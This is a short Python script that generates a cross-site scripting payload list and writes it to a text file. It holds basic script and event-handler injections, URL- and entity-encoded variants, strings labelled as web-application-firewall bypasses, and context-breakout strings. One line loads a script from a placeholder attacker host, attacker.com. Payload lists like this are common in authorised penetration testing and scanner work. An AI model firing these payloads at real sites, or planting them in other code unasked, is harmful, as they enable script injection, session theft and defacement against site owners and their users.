# generate_payloads.py - Generate comprehensive XSS payload list
payloads = []

# Basic payloads
basic = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    '<body onload=alert(1)>'
]

# Encoded variants
encoded = [
    '%3Cscript%3Ealert(1)%3C%2Fscript%3E',
    '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
    '\\u003Cscript\\u003Ealert(1)\\u003C/script\\u003E'
]

# WAF bypass variants
waf_bypass = [
    '<ScRiPt>alert(1)</ScRiPt>',
    '<script/src=//attacker.com/xss.js>',
    '<img/src=x/onerror=alert(1)>',
    '<svg/onload=alert`1`>'
]

# Context-specific
context = [
    '";alert(1);//',
    '\'-alert(1)-\'',
    '}</script><script>alert(1)',
    '<?php echo "xss"; ?>'
]

# Save all
with open('xss_payloads.txt', 'w') as f:
    for payload in basic + encoded + waf_bypass + context:
        f.write(payload + '\n')
